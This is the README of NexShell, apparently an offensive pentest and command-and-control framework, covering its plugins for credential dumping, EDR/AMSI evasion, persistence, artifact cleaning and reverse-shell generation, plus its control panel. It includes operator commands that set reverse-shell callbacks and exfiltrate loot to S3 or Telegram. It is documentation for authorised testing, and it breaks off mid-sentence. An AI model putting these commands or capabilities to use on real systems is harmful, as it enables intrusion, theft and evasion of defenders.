# NexShell v3 — Unified Pentest Operations Platform

<div align="center">

```
             .o oOOOOOOOo                                            OOOo
             Ob.OOOOOOOo  OOOo.      oOOo.                      .adOOOOOOO
             OboO"".OOo. .oOOOOOo.    OOOo.oOOOOOo..'OO
             OOP.oOOOOOOOOOOO "POOOOOOOOOOOo.   `"OOOOOOOOOP,OOOOOOOOOOOB'
             `O'OOOO'     `OOOOo"OOOOOOOOOOO` .adOOOOOOOOO"oOOO'    `OOOOo
             .OOOO'            `OOOOOOOOOOOOOOOOOOOOOOOOOO'            `OO
             OOOOO                 '"OOOOOOOOOOOOOOOO"`                oOO
            oOOOOOba.                .adOOOOOOOOOOba               .adOOOOo.
           oOOOOOOOOOOOOOba.    .adOOOOOOOOOO@^OOOOOOOba.     .adOOOOOOOOOOOO
          OOOOOOOOOOOOOOOOO.OOOOOOOOOOOOOO"`  '"OOOOOOOOOOOOO.OOOOOOOOOOOOOO
          "OOOO"       "YOoOOOOMOIONODOO"`  .   '"OOROAOPOEOOOoOY"     "OOO"
             Y           'OOOOOOOOOOOOOO: .oOOo. :OOOOOOOOOOO?'         :`
             :            .oO%OOOOOOOOOOo.OOOOOO.oOOOOOOOOOOOO?
                          oOOP"%OOOOOOOOoOOOOOOO?oOOOOO?OOOO"OOo
                          '%o  OOOO"%OOOO%"%OOOOO"OOOOOO"OOO':
                               `$"  `OOOO' `O"Y ' `OOOO'  o
                                      OP"          : o
              Nexus of Shell Operations  *  Elite Reverse Shell Commander
```

![Python](https://img.shields.io/badge/Python-3.9+-purple?logo=python&logoColor=white)
![Version](https://img.shields.io/badge/Version-3.0.0-blueviolet)
![Platform](https://img.shields.io/badge/Platform-Linux%20%7C%20Windows%20%7C%20macOS-blue)
![License](https://img.shields.io/badge/License-MIT-lime)
![Author](https://img.shields.io/badge/Author-vulnquest58-orange)
![Files](https://img.shields.io/badge/Files-161%20Python-red)
![Lines](https://img.shields.io/badge/Lines-80%2C800%2B-green)
![Commands](https://img.shields.io/badge/CLI%20Commands-59-orange)
![Plugins](https://img.shields.io/badge/Plugins-58%20Professional-crimson)
![Tools](https://img.shields.io/badge/Tools%20Dir-linux%20%7C%20windows%20%7C%20scripts%20%7C%20loot-teal)

</div>

> **NexShell** is a **Unified Pentest Operations Platform** managing sessions, assets, findings, evidence, transport channels, operation scope, credential inventory, timelines, and a **professional plugin engine** covering modern 2025/2026 attack vectors — from a single REPL or the v3 C2 control panel. The core REPL is stdlib-only; C2 extras are optional.

---

## Real Stats (v3.0 — October 2026)

| Metric | Value |
|--------|-------|
| Python source files | **161** |
| Total lines of code | **80,800+** |
| Total repository size | **~8.5 MB** |
| CLI commands | **59** (68 handlers incl. aliases) |
| Professional plugins | **58** |
| Automated tests | **193** |
| MITRE ATT&CK TTPs mapped | **30+** |
| Core REPL dependencies | stdlib only |
| C2 dependencies | `fastapi`, `uvicorn`, `pydantic`, `websockets`, `cryptography` |
| SQLite persistence | Yes |
| Native terminal operator UI | Yes |
| C2 browser panel + neural map | Optional |
| Cross-platform | Linux / Windows / macOS |

---

## What is New in v2

| Feature | v1 | v2 |
|---------|:--:|:--:|
| SQLite persistence | No | Yes |
| Real-time Web Dashboard | No | Yes |
| WebSocket + HTTP transport | No | Yes |
| Operation scope + timeline + checklist | No | Yes |
| Service inventory + credential store | No | Yes |
| Persistent notes | No | Yes |
| Engagement templates (4 types) | No | Yes |
| Asset inventory (Hosts) | No | Yes |
| Security findings | No | Yes |
| Evidence + chain of custody | No | Yes |
| MITRE ATT&CK mapping (30+ TTPs) | No | Yes |
| Attack playbooks | No | Yes |
| Automated workflows (DAG) | No | Yes |
| Professional plugin engine | No | Yes |
| Rule engine (8 built-in rules) | No | Yes |
| Report generation (MD/HTML/JSON) | No | Yes |
| Health monitor + analytics | No | Yes |
| Explainable decision engine + ranked next actions | No | Yes |
| OPSEC profiles (ghost/paranoid) | basic | Full |
| Event bus (async pub/sub) | No | Yes |
| 58 Professional Plugins | No | Yes |
| Cloud/K8s/AD/Container coverage | No | Yes |
| 2025-2026 CVE detection | No | Yes |
| Professional REPL (prompt_toolkit + Rich) | No | Yes |
| Tools directory (linux/windows/scripts/loot) | No | Yes |

---

## Architecture

```
nexshell/
|-- nexshell.py              # Main REPL -- 59 CLI commands, 5,000+ lines
|
|-- core/                    # Framework kernel
|   |-- decision.py          # Explainable action ranking engine
|   |-- event_bus.py         # Async pub/sub event dispatcher
|   |-- plugin.py            # NexPlugin base + auto-discovery registry
|   |-- rules.py             # Rule engine -- 8 auto-detection rules
|   |-- scheduler.py         # Priority task queue + background workers
|   `-- workflow.py          # DAG workflow engine -- 4 built-in workflows
|
|-- db/                      # SQLite persistence layer
|   |-- database.py          # NexDB -- full CRUD for all entities
|   `-- schema_v2.py         # Schema: hosts, findings, operations, evidence
|
|-- modules/                 # Transport + utilities
|   |-- transport.py         # TLS listener + HTTP tunnel v1
|   |-- transport_compat.py  # Backward compat shim
|   |-- transport/           # v2 enhanced transport package
|   |   |-- http_tunnel.py   # HTTP covert channel (XOR, multi-agent, jitter)
|   |   `-- websocket.py     # RFC 6455 WebSocket (multi-client, ping/pong)
|   |-- loot.py              # Loot collection -> SQLite
|   |-- ops.py               # Operations helpers
|   |-- opsec.py             # OPSEC profile enforcement
|   |-- session_manager.py   # Session lifecycle management
|   |-- ui.py                # UI helpers / Rich output
|   `-- windows.py           # Windows-specific utilities
|
|-- web/                     # C2 control panel assets (vanilla JS/CSS)
|   `-- templates/
|       |-- index.html       # Control-plane shell -- login + 7 views
|       `-- assets/
|           |-- app.css      # Dark control-plane styling
|           |-- app.js       # REST/WS client + neural graph renderer
|           `-- favicon.svg  # NexShell mark
|
|-- operations/              # Engagement management
|   |-- operation.py         # Operation workspace (scope, objectives)
|   |-- scope.py             # CIDR scope manager + in/out-of-scope check
|   |-- timeline.py          # Engagement timeline -- 10 event types
|   `-- checklist.py         # Pentest (25 items) + CTF (10 items) checklists
|
|-- inventory/               # Asset intelligence
|   |-- hosts.py             # HostInventory + FindingsManager + attack graph
|   |-- services.py          # ServiceInventory -- 60+ port maps, nmap parser
|   |-- credentials.py       # CredentialStore -- dedup, type detect, crack track
|   `-- tags.py              # Tagging system
|
|-- knowledge/               # OSINT + reference knowledge
|   |-- mitre.py             # MITRE ATT&CK (30+ TTPs) + PlaybookEngine
|   `-- notes.py             # Persistent notes -- search, pin, tag, export
|
|-- evidence/                # Chain of custody
|   `-- collector.py         # SHA256 hash, timestamp, ZIP export
|
|-- reports/                 # Report generation
|   `-- reporter.py          # Markdown + HTML + JSON output
|
|-- config/                  # Configuration management
|   |-- profiles.py          # 3 OPSEC profiles + 4 operator roles
|   `-- templates.py         # 4 engagement templates
|
|-- services/                # Platform services
|   `-- health.py            # Health monitor + analytics engine
|
|-- models/                  # Shared data models
|   `-- __init__.py          # Host, Service, Finding, Evidence, Operation
|
|-- plugins/                 # 58 auto-discovered professional plugins
|   |
|   |   # Wave 1 -- Core Recon & Post-Exploitation
|   |-- auto_enum_linux.py        # Linux post-exploitation enumeration v3.0
|   |-- auto_enum_windows.py      # Windows post-exploitation enumeration v3.0
|   |-- privesc_scanner.py        # Linux privilege escalation scanner v3.0
|   |-- cred_hunter.py            # Multi-source credential hunter v3.0
|   |-- network_scout.py          # Network discovery + banner grabbing v3.0
|   |-- persistence_check.py      # Persistence mechanism detection v3.0
|   |-- cloud_recon.py            # Cloud recon (AWS/GCP/Azure/K8s) v1.0
|   |-- ad_attack.py              # Active Directory attack suite v1.0
|   |-- container_escape.py       # Container/K8s escape detection v1.0
|   |-- lateral_mover.py          # Lateral movement vector assessment v1.0
|   |
|   |   # Wave 2 -- Advanced Attack Modules
|   |-- amsi_bypass.py            # AMSI bypass suite v2.0
|   |-- api_enum.py               # API endpoint enumeration v2.0
|   |-- artifact_cleaner.py       # Forensic artifact cleaner v2.0
|   |-- attack_path_analyzer.py   # Attack path analysis v2.0
|   |-- browser_cred_extractor.py # Browser credential extractor v2.0
|   |-- capabilities_exploiter.py # Linux capabilities exploiter v2.0
|   |-- data_exfiltrator.py       # Multi-channel data exfiltrator v2.0
|   |-- database_enum.py          # Database enumeration v2.0
|   |-- dns_enum.py               # DNS enumeration v2.0
|   |-- edr_evasion_suite.py      # EDR evasion techniques v2.0
|   |-- email_enum.py             # Email enumeration v2.0
|   |-- etw_patcher.py            # ETW event tracing patcher v2.0
|   |-- kernel_exploit_suggester.py # Kernel exploit suggester v2.0
|   |-- kernel_module_loader.py   # Kernel module loader v2.0
|   |-- lsass_dumper.py           # LSASS memory dumper v2.0
|   |-- network_pivot_detector.py # Network pivot detector v2.0
|   |-- network_topology_mapper.py # Network topology mapper v2.0
|   |-- ntds_extractor.py         # NTDS.dit extractor v2.0
|   |-- ntlm_relay_automator.py   # NTLM relay automator v2.0
|   |-- obfuscation_engine.py     # Multi-technique obfuscation v2.0
|   |-- pass_the_hash.py          # Pass-the-hash toolkit v2.0
|   |-- persistence_implanter.py  # Multi-mechanism persistence v2.0
|   |-- process_injection_suite.py # Process injection techniques v2.0
|   |-- psexec_automator.py       # PsExec automator v2.0
|   |-- rdp_pivot.py              # RDP pivot & hijacking v2.0
|   |-- risk_scoring_engine.py    # CVSS-based risk scoring v2.0
|   |-- sam_hive_extractor.py     # SAM hive extractor v2.0
|   |-- smb_exploiter.py          # SMB exploitation suite v2.0
|   |-- ssh_enum.py               # SSH enumeration v2.0
|   |-- ssh_pivot_automator.py    # SSH pivot automator v2.0
|   |-- sudo_abuse_suite.py       # Sudo abuse techniques v2.0
|   |-- timestomper.py            # Timestamp manipulation v2.0
|   |-- token_impersonator.py     # Windows token impersonation v2.0
|   |-- uac_bypass_suite.py       # UAC bypass suite v2.0
|   |-- vault_cred_extractor.py   # Windows Credential Manager v2.0
|   |-- web_app_enum.py           # Web application enumeration v2.0
|   |-- windows_kernel_exploit.py # Windows kernel exploits v2.0
|   |-- windows_privesc_automator.py # Windows privesc automation v2.0
|   `-- wmi_executor.py           # WMI-based execution v2.0
|   |
|   |   # Wave 3 -- Post-Exploitation Engine
|   |-- smart_tty_upgrade.py      # 7-stage TTY upgrade engine v2.0
|   |-- file_transfer_engine.py   # 12-method file transfer v2.0
|   |-- persistence_engine.py     # 16-mechanism persistence v2.0
|   |-- port_sniffer.py           # Port scan + session recorder v2.0
|   |-- local_file_sharer.py      # HTTP file share from tools/ v2.0
|   |-- reverse_shell_generator.py # 20+ payloads + obfuscation v2.0
|   |-- command_queue.py          # SQLite command queue + retry v2.0
|   `-- cloud_integration.py      # S3/Azure/GCS + notifications v2.0
|
`-- tools/                   # Shared tools directory
    |-- linux/               # Linux: linpeas, pspy64, socat, chisel...
    |-- windows/             # Windows: winpeas, mimikatz, Rubeus...
    |-- scripts/             # Helper scripts
    |-- loot/                # Extracted files (auto-populated)
    `-- README.md            # Usage guide
```

---

## Quick Start

```bash
git clone https://github.com/vulnquest58/nexshell
cd nexshell
python nexshell.py
```

```
# C2 control plane (run in a separate terminal)
python -m c2.server

# Interactive C2 operator terminal (no browser required)
python nexshell.py --tui

# Interactive shell REPL
(NexShell)> help               # Show all 59 commands
(NexShell)> decide 5           # Rank the five best next actions
(NexShell)> plugins list       # List all 58 loaded plugins
(NexShell)> health             # System health check
```

Optional - with prompt_toolkit + Rich (Metasploit-style):

```bash
pip install prompt_toolkit rich
python nexshell.py -p 4444             # Start with listener
python nexshell.py -p 4444 --op ops1  # Named operation
python nexshell.py --opsec ghost       # Ghost OPSEC mode
```

---

## Interactive Operator Terminal

NexShell now has a native terminal operator interface for the v3 C2. It replaces
the browser workflow for day-to-day operations and runs entirely inside the
terminal.

```bash
# Terminal 1
python -m c2.server

# Terminal 2
python nexshell.py --tui
# or: python -m c2.tui
# or: nexshell-tui
```

The terminal authenticates against the same JWT API as the optional browser
control panel. Point the login screen at `http://127.0.0.1:8000` for a local
server, or at a remote C2 URL when operating over a trusted tunnel.

| View | Description |
|------|-------------|
| Overview | Operation posture, target/task/service/credential/finding counts, separated target cards, and ranked next actions |
| Command | Target selector, live task transcript, command composer, OS-aware quick commands, and target context |
| Targets | Searchable target cards with platform badges, integrity, identity, services, tags, metadata, and task totals |
| Credentials | Vault-backed inventory without exposing secret values |
| Activity | Recent agent and operator events with severity and source |

| Key | Action |
|-----|--------|
| `Ctrl+R` | Refresh all views |
| `Ctrl+L` | Disconnect and return to login |
| `Ctrl+Q` | Quit |
| `Enter` | Submit command or open a selected target card |
| `Tab` / arrows | Move focus and navigate tables |

Environment shortcuts for scripted or kiosk startup:

```bash
export NEXSHELL_TUI_URL=http://127.0.0.1:8000
export NEXSHELL_TUI_USERNAME=admin
export NEXSHELL_TUI_PASSWORD='your-operator-password'
python nexshell.py --tui
```

For a one-shot authenticated session, set `NEXSHELL_TUI_TOKEN` to a valid JWT.
Passwords and tokens are never written to disk by the TUI.

Install terminal dependencies with:

```bash
pip install -r requirements_c2.txt
```

---

## Professional REPL

A Metasploit-style interactive interface built on `prompt_toolkit` + `Rich` (optional install).

| Feature | Details |
|---------|--------|
| Tab completion | All 59 commands + all 58 plugin names |
| History | Persistent across sessions (.nexshell/history) |
| Auto-suggest | Arrow right to accept suggestions from history |
| Bottom toolbar | Live sessions/listeners/plugins/opsec/time |
| Rich tables | help, sessions, plugins list, payloads |
| Progress spinner | Shows during plugin execution |
| -p PORT | Auto-start listeners at launch |
| --op NAME | Named operation context |
| --opsec PROFILE | normal / ghost / paranoid at startup |
| --no-banner | Skip banner for scripted use |

---

## Plugin System

NexShell ships with **58 professional-grade plugins** organized in three waves.
Every plugin features:

- Auto-finding generation with severity mapping (Critical/High/Medium/Low)
- MITRE ATT&CK technique tagging on every finding
- Exploitation guidance embedded in findings
- Automatic loot collection to SQLite
- EventBus integration for real-time dashboard push
- Coverage of 2025-2026 CVEs and modern attack vectors

### Wave 1 — Core Plugins (v3.0)

Upgraded from v2.0 with modern 2025-2026 threat coverage.

#### auto-enum-linux - Linux Post-Exploitation Enumeration

```
(NexShell)> plugins run auto-enum-linux
```

- System info, kernel, OS details
- Users, sudo rights, SUID/GUID binaries
- Network interfaces, open ports, ARP table
- Cloud/K8s context: AWS/GCP/Azure IMDS, K8s service account tokens
- eBPF process/socket tracking programs
- SELinux/AppArmor policy detection
- Sudo CVE-2023-22809 detection, PwnKit (CVE-2021-4034) detection
- 2025-2026 CVE checks: CVE-2025-32462/32463, CVE-2026-3888 (Snapd)

#### auto-enum-windows - Windows Post-Exploitation Enumeration

```
(NexShell)> plugins run auto-enum-windows
```

- System info, patches, installed software, local users, groups, privileges
- Entra ID (Azure AD): dsregcmd /status, PRT token detection
- Microsoft Defender exclusions, LAPS passwords, DPAPI blobs
- GPP cpassword in SYSVOL, AppLocker and WDAC policy extraction
- BitLocker status, WSUS-over-HTTP (MitM attack surface)
- Token manipulation: SeImpersonatePrivilege, SeDebugPrivilege, SeTakeOwnershipPrivilege

#### privesc-scanner - Linux Privilege Escalation Scanner

```
(NexShell)> plugins run privesc-scanner
```

- SUID/SGID binaries with GTFOBins mapping
- Sudo misconfigurations, world-writable files and cron jobs
- Kernel exploit mapping: CVE-2025-32462/32463, CVE-2026-3888, CVE-2024-1086, CVE-2023-4911
- Container/cloud breakout indicators, LD_PRELOAD abuse detection

#### cred-hunter - Multi-Source Credential Hunter

```
(NexShell)> plugins run cred-hunter
```

- Config files, shell histories, .env files, IaC & Terraform state files
- SaaS tokens: Stripe, Twilio, SendGrid, Vercel, NPM, GitHub, Slack
- Cloud credentials: AWS keys, GCP ADC, Azure tokens
- Database URIs, Docker registry configs, Kubernetes secrets
- SSH private keys, GPG keys, Browser saved passwords (Chrome/Firefox)

#### network-scout - Network Discovery & Enumeration

```
(NexShell)> plugins run network-scout --nmap
```

- Network interface enumeration (IPv4 + IPv6), nmap integration with banner grabbing
- Kubernetes & DevOps ports: 6443, 8080, 2379 (etcd), 10250 (kubelet)
- gRPC/Istio service mesh detection, SMBv1 EternalBlue detection
- Service fingerprinting for 80+ port types, firewall rule enumeration

#### persistence-check - Persistence Mechanism Detection

```
(NexShell)> plugins run persistence-check
```

Linux: systemd units, cron/at jobs, D-Bus/Polkit, udev rules, eBPF programs, MOTD scripts
Windows: Registry Run keys, Scheduled Tasks, COM hijacking, WMI subscriptions, IIS webshells
Cloud: Azure AD app secrets, CI/CD hook scripts (GitHub Actions, GitLab CI)

---

### Wave 2 — Advanced Attack Plugins (v1.0/v2.0)

New plugins targeting modern enterprise attack surfaces.

#### cloud-recon - Cloud Environment Enumeration

```
(NexShell)> plugins run cloud-recon --provider aws
(NexShell)> plugins run cloud-recon --deep
```

MITRE: T1552.005

- AWS (16 checks): IMDSv1/v2, IAM credential chain, ECS/Lambda credentials, SSO tokens
- GCP (12 checks): Metadata service, service account OAuth2 tokens, ADC credentials
- Azure (9 checks): IMDS, Managed Identity tokens (ARM/Key Vault/Graph), CLI token cache
- Kubernetes (12 checks): ServiceAccount JWT, RBAC enumeration, cluster-admin detection
- IaC (7 checks): Terraform state, .tfvars, Pulumi credentials, Ansible vault files

#### ad-attack - Active Directory Attack Suite

```
(NexShell)> plugins run ad-attack
(NexShell)> plugins run ad-attack --adcs
```

MITRE: T1558

- Kerberoasting, AS-REP Roasting, Unconstrained/Constrained/RBCD delegation
- AD CS ESC1-ESC11: Vulnerable template detection, SubCA abuse, Web Enrollment
- Shadow Credentials, GMSA password extraction, RODC abuse
- DCSync ACEs, GenericAll/WriteDACL, AdminSDHolder, DNS Admins DLL injection
- Auto-generates exploitation chains at scan completion
- Relevant CVEs: CVE-2024-21320 (Kerberos Relay), CVE-2021-1675 (PrintNightmare), CVE-2022-26923 (AD CS)

#### container-escape - Container & Kubernetes Security

```
(NexShell)> plugins run container-escape --k8s-only
```

MITRE: T1611 — Escape to Host

| CVE | Software | Description | Severity |
|-----|----------|-------------|----------|
| CVE-2024-21626 | runc < 1.1.12 | Leaky Vessels workingDir escape | Critical |
| CVE-2024-10220 | runc < 1.1.13 | Container breakout | Critical |
| CVE-2024-41110 | Docker < 27.3.1 | AuthZ plugin bypass | Critical |
| CVE-2024-45310 | containerd < 1.7.22 | shim API escape | Critical |
| CVE-2023-2640/32629 | Ubuntu OverlayFS | LPE (AlienCrash) | Critical |
| CVE-2019-5736 | runc < 1.0.0 | runc exec overwrite | Critical |

#### lateral-mover - Lateral Movement Vector Assessment

```
(NexShell)> plugins run lateral-mover --subnet 192.168.1.0/24
```

MITRE: T1021

- Windows: Kerberos ticket cache, WDigest detection, SMB signing, LLMNR/NBT-NS
- Linux: Kerberos cache files, SSH keys, known_hosts, .netrc/.pgpass credentials
- Remote: SMB null sessions, ADMIN$/C$ access, WMI/WinRM/SSH enumeration (up to 20 hosts)
- Auto-generates actionable lateral movement attack chains

---

### Wave 3 — Post-Exploitation Engine (v2.0)

Advanced post-exploitation suite. Zero external dependencies — stdlib only.

#### smart-tty-upgrade - 7-Stage TTY Upgrade

```
(NexShell)> plugins run smart-tty-upgrade --stage python
```

Auto-detects: python3 -> python -> perl -> expect -> socat -> script -> /bin/sh
MITRE: T1059

#### file-transfer-engine - 12-Method File Transfer

```
(NexShell)> plugins run file-transfer-engine --upload /path/to/file
(NexShell)> plugins run file-transfer-engine --detect
```

Linux: base64, wget, curl, python3-http, nc, socat, scp, rsync
Windows: certutil, PowerShell IWR, bitsadmin, mshta
SHA256 integrity verification + OPSEC-aware method selection
MITRE: T1105

#### persistence-engine - 16-Mechanism Persistence

```
(NexShell)> plugins run persistence-engine --mechanism systemd
(NexShell)> plugins run persistence-engine --auto-reconnect --lhost 10.0.0.1 --lport 4444
```

MITRE: T1547, T1053, T1543, T1546

| Mechanism | Platform | Root? | Risk |
|-----------|----------|-------|------|
| User Crontab | Linux | No | Medium |
| System Crontab | Linux | Yes | High |
| Systemd User Service | Linux | No | Low |
| Systemd System Service | Linux | Yes | Medium |
| SSH Authorized Keys | Linux | No | Medium |
| Registry Run HKCU | Windows | No | Low |
| Registry Run HKLM | Windows | Yes | Medium |
| Scheduled Task | Windows | No | Medium |
| WMI Event Subscription | Windows | Yes | Medium |
| Windows Service | Windows | Yes | Medium |

#### port-sniffer - Port Scanner & Session Recorder

```
(NexShell)> plugins run port-sniffer --scan --target 192.168.1.5
(NexShell)> plugins run port-sniffer --record=4444
```

Parallel scan of ports 1000-9999 (200 threads), background TCP session recording to timestamped .log files
MITRE: T1040, T1049

#### local-file-sharer - Smart HTTP File Server

```
(NexShell)> plugins run local-file-sharer --linux
(NexShell)> plugins run local-file-sharer --windows
```

Auto port detection (9001-9100), wget/curl/PowerShell download commands, download counter
MITRE: T1105

#### reverse-shell-gen - 20+ Payload Generator

```
(NexShell)> plugins run reverse-shell-gen --lhost 10.0.0.1 --lport 4444
(NexShell)> plugins run reverse-shell-gen --lang python3 --obfuscate
```

Linux: bash, python3, perl, ruby, php, awk, socat, netcat, openssl, nodejs
Windows: PowerShell, PowerShell-Base64, python3, mshta, certutil
Obfuscation: Base64, variable substitution, char array, AMSI bypass wrapper
MITRE: T1059, T1027

#### command-queue - SQLite Command Queue

```
(NexShell)> plugins run command-queue --add "whoami" --session 1 --priority 1
(NexShell)> plugins run command-queue --run --session 1
```

SQLite-backed, priority-based (1=highest, 10=lowest), exponential backoff retry, dry-run mode
MITRE: T1651

#### cloud-integration - Cloud Exfil & Notifications

```
(NexShell)> plugins run cloud-integration --telegram --token T --chat C --msg "pwned!"
(NexShell)> plugins run cloud-integration --s3 PRESIGNED_URL --upload-loot
```

Upload: AWS S3, Azure Blob, GCS, custom HTTP
Notify: Telegram Bot API, Discord Webhook, Slack Incoming Webhook
MITRE: T1567, T1567.002

---

## CLI Commands Reference

### Transport & Shells

| Command | Description |
|---------|-------------|
| `listeners` | Manage reverse shell listeners |
| `connect` | Connect to a listener |
| `payloads` | Generate reverse shell payloads |
| `transport list` | List all transport types (tcp/tls/http/ws/doh) |
| `transport http [port]` | Start HTTP covert channel server |
| `transport ws [port]` | Start WebSocket C2 server |
| `transport agent <type> <host> <port>` | Generate agent payload |

### Session Operations

| Command | Description |
|---------|-------------|
| `sessions` | List all sessions |
| `use <id>` | Interact with session |
| `run <cmd>` | Run command in active session |
| `upload / download` | File transfer |
| `portfwd add -l <lport> -r <rhost> -p <rport>` | TCP port forward through the session (requires Python on target) |
| `portfwd list` / `portfwd stop <lport\|all>` | Manage active port forwards |
| `quickenum` | Auto enumeration |
| `privesc` | Privilege escalation suggestions |
| `credharvest` | Auto credential harvest |

### Operation Management

| Command | Description |
|---------|-------------|
| `operation new <name>` | Create new engagement |
| `operation active` | Show active operation |
| `scope add <ip/cidr>` | Add IP/CIDR to scope |
| `scope check <ip>` | Check if IP is in scope |
| `timeline add <event>` | Record engagement event |
| `timeline show` | Display ASCII timeline |
| `checklist show` | Show engagement checklist |
| `checklist complete <key>` | Mark item complete |
| `template list` | List engagement templates |
| `template apply <name>` | Apply template to operation |

### Asset Intelligence

| Command | Description |
|---------|-------------|
| `host add <ip>` | Add host to inventory |
| `host list` | List all hosts |
| `svc add <ip> <port>` | Add service |
| `svc interesting` | Show high-value services |
| `creds add` | Add credential manually |
| `creds hashes` | Show all hashes |
| `graph` | ASCII attack graph |
| `finding add` | Add security finding |

### Knowledge & Notes

| Command | Description |
|---------|-------------|
| `note add [text]` | Add persistent note |
| `note search <kw>` | Search notes |
| `note pin <id>` | Pin important note |
| `mitre list` | List MITRE techniques |
| `mitre search <term>` | Search techniques |
| `playbook run <name>` | Run attack playbook |

### Evidence & Reporting

| Command | Description |
|---------|-------------|
| `evidence capture <file>` | Capture evidence with hash |
| `evidence export` | Export ZIP archive |
| `report generate` | Generate pentest report |
| `report generate --format html` | HTML report |

### Platform

| Command | Description |
|---------|-------------|
| `health` | Full health check |
| `stats` | Analytics dashboard |
| `decide [N] [--goal G] [--risk R]` | Rank the best next actions with reasons and commands |
| `config show` | Show active OPSEC profile |
| `config set ghost` | Switch to ghost mode |
| `plugins list` | List loaded plugins |
| `plugins run <name>` | Execute plugin in active session |
| `plugins info <name>` | Show plugin metadata + MITRE IDs |
| `workflow list` | List available workflows |
| `workflow run <name>` | Execute workflow |
| `db stats` | Database statistics |
| `web status` | Retired v2 dashboard hook; use `python -m c2.server` for the C2 control panel |

---

## C2 Control Panel

The primary operator surface is the terminal application documented above. An
optional browser control panel is also served by the FastAPI C2 server:

```bash
python -m c2.server
# TUI:     python nexshell.py --tui
# Browser: http://127.0.0.1:8000/dashboard/
# API:     http://127.0.0.1:8000/api/v1
```

On first start, set `NEXSHELL_ADMIN_PASSWORD` or capture the generated one-time admin password from stderr. The dashboard uses the same JWT auth as the API and receives live updates over `/ws/gui`.

| View | Description |
|------|-------------|
| Overview | Live target/credential counts, activity, severity mix, ranked next actions, recent events |
| Targets | Filterable target fabric with host, OS, user, integrity, access, services, and tags |
| Neural Map | Folder-aware target graph with directory groups, curated palettes and living ambience |
| Task Queue | Queue shell/plugin tasks against enrolled targets |
| Credentials | Vault-backed credential inventory with source and verification state |
| Plugins | Browse all 58 plugins, run one against a target, and see signature status |
| Loot & Evidence | Harvested loot, findings and chain-of-custody items with a signed bundle export |
| Security Posture | Every hardening control and whether it is actually enforced on this deployment |
| Settings | Every operator-tunable value with its provenance, restart requirement and secret rotation |
| Event Stream | Live operator/agent event feed |
| Reports | Engagement evidence views and JSON snapshot export |

Features: target dossier drawer, command palette, collision-aware graph labels (toggle with **Labels**), REST fallback plus WebSocket updates, responsive layout, and a bundled SVG favicon — no CDN or frontend build step.

### Settings

![Settings](docs/images/settings-general.png)

`Settings` is the single surface for every operator-tunable value in the C2
server, split across five sub-tabs so one page never becomes a wall of rows:
**General** (server, ports, session), **Security** (signing, encryption, scope,
secrets), **Network & proxy**, **Beacons**, and **Accounts**.

It is deliberately **not** a plain form — four properties make it usable in a
real engagement:

**Provenance on every field.** Each row reports where its effective value came
from: `config` (the file), `env` (an environment variable), or `default`. A value
pinned by the environment is rendered **read-only** with the variable name
shown, because writing the file would be silently overridden at the next start
— the classic trap this field exists to prevent.

**Restart semantics stated, not guessed.** Values the process has already baked
in (bind address, ports, debug flag, database path) carry a `restart` badge;
everything else is applied live and says `live`. A save response lists exactly
which keys need a restart.

**Validation is server-side.** Bounds and enums are enforced by the API, so a
direct `PUT` cannot push `port: 99999`. Rejected keys come back with a reason
per field while the valid ones still apply.

**Destructive and network values are probeable before saving.** Every port has a
`Check` button that binds the port on the live interface, and the proxy block has
`Test proxy`, which opens a real TCP connection — so a mistake surfaces now
instead of at the next restart.

| Tab | Contents |
|---|---|
| General | bind address, debug mode, log level, database path |
| General · Ports | C2 API port, legacy dashboard port, default listener port (each with a bind probe) |
| General · Authentication | session lifetime, per-agent-keys-only trust mode |
| Security | plugin signing, payload signing (`off`/`warn`/`enforce`) |
| Security · Data | encryption-at-rest policy (`off`/`sensitive`/`all`) |
| Security · Scope | scope enforcement, multi-operator claim enforcement |
| Security · Secrets | JWT signing key and beacon root key fingerprints, API keys |
| Network & proxy | enable, protocol (`http`/`https`/`socks5`), host, port, username, password, bypass list, connection test |
| Beacons | default sleep and jitter for newly enrolled implants |
| Accounts | edit username, role and password; enable/disable; create |

![Proxy configuration](docs/images/settings-proxy.png)

**Operator editing.** Each account row has `Edit`, which opens an inline editor
for username (rename), role, and a password with a repeat field. The server
enforces the same rules as creation and refuses the two lockouts: you cannot
demote or disable your own account, and the last active admin cannot be demoted
or removed. A disabled account can be re-enabled from the same row.

![Accounts and operator editor](docs/images/settings-accounts.png)

**Upstream proxy.** When enabled, the C2 applies it to its own outbound requests
(`proxy_env()` also exposes `HTTP(S)_PROXY`/`NO_PROXY` for libraries that honour
the convention). Implant transports are deliberately unaffected — they have their
own channel. The password is write-only: the API returns a fingerprint, the
field renders as a password input with a `stored …` placeholder, and submitting
it blank keeps the current secret.

Secrets are **never returned**: the page shows a SHA-256 fingerprint and a
`Rotate` action guarded by an explicit `ROTATE` confirmation, because rotating
`secret_key` signs every operator out and rotating `agent_key` invalidates every
derived implant key. Issuing an API key returns the value exactly once.

Policy choices made here are **persisted** (`policy_overrides` in
`c2_config.json`) and re-applied at import time, so a restart keeps them without
requiring the operator to export anything. An explicit environment value always
wins over a persisted override.

### Neural target graph

The graph is generated from live agent telemetry and SQLite records using a stable deterministic layout, so refreshes and live service updates preserve node positions and the current viewport. Node types include `target`, `service`, `connection`, `identity`, `credential`, `task`, `risk`, `agent`, `profile`, `tag`, `meta`, and `group-index`. The `connection` node represents the port on which the target reached back when that context is reported. Target and service labels are shown by default; additional attribute labels are revealed from the graph toolbar.

![Neural map](docs/images/neural-map-3d.png)

The map is a **perspective 3D scene**, not a scaled 2D canvas. Every node carries
a depth coordinate, the camera projects with a real perspective divide, and the
scene is drawn strictly back-to-front so nearer nodes occlude farther ones.

**Semantic depth, not decoration.** Depth is derived from the directory-group
ordering: each group occupies its own plane, tier-0 nearest the viewer and the
long tail receding. Attribute nodes hug their parent's plane with a small
deterministic offset, so a cluster reads as a cloud instead of a decal. Nothing
is random, so a refresh reproduces the same volume exactly.

**Lit spheres and volume hulls.** Nodes are shaded with an off-centre highlight
over the base fill, sized by the perspective divide and dimmed/cooled with
distance. Group hulls are projected from their members' own planes, squashed by
the camera tilt, so a cluster reads as a volume rather than a flat bubble.

| Control | Behaviour |
|---|---|
| Drag empty space | Orbit the camera (yaw + clamped pitch, ±66°) |
| Shift-drag | Pan |
| Wheel | Dolly toward the cursor |
| Double-click / **Reset view** | Return to the default orbit and tilt |
| **Orbit** button | Slow automatic rotation, frame-rate independent |
| Display → Tilt | Camera pitch, −1.1 … 1.1 rad |
| Display → Depth | Group-plane separation, 0 … 2.5 |
| Display → Orbit | Automatic rotation speed |

Auto-orbit advances from elapsed time rather than frame count, and the frame
delta is clamped, so a backgrounded tab does not whip the camera around when it
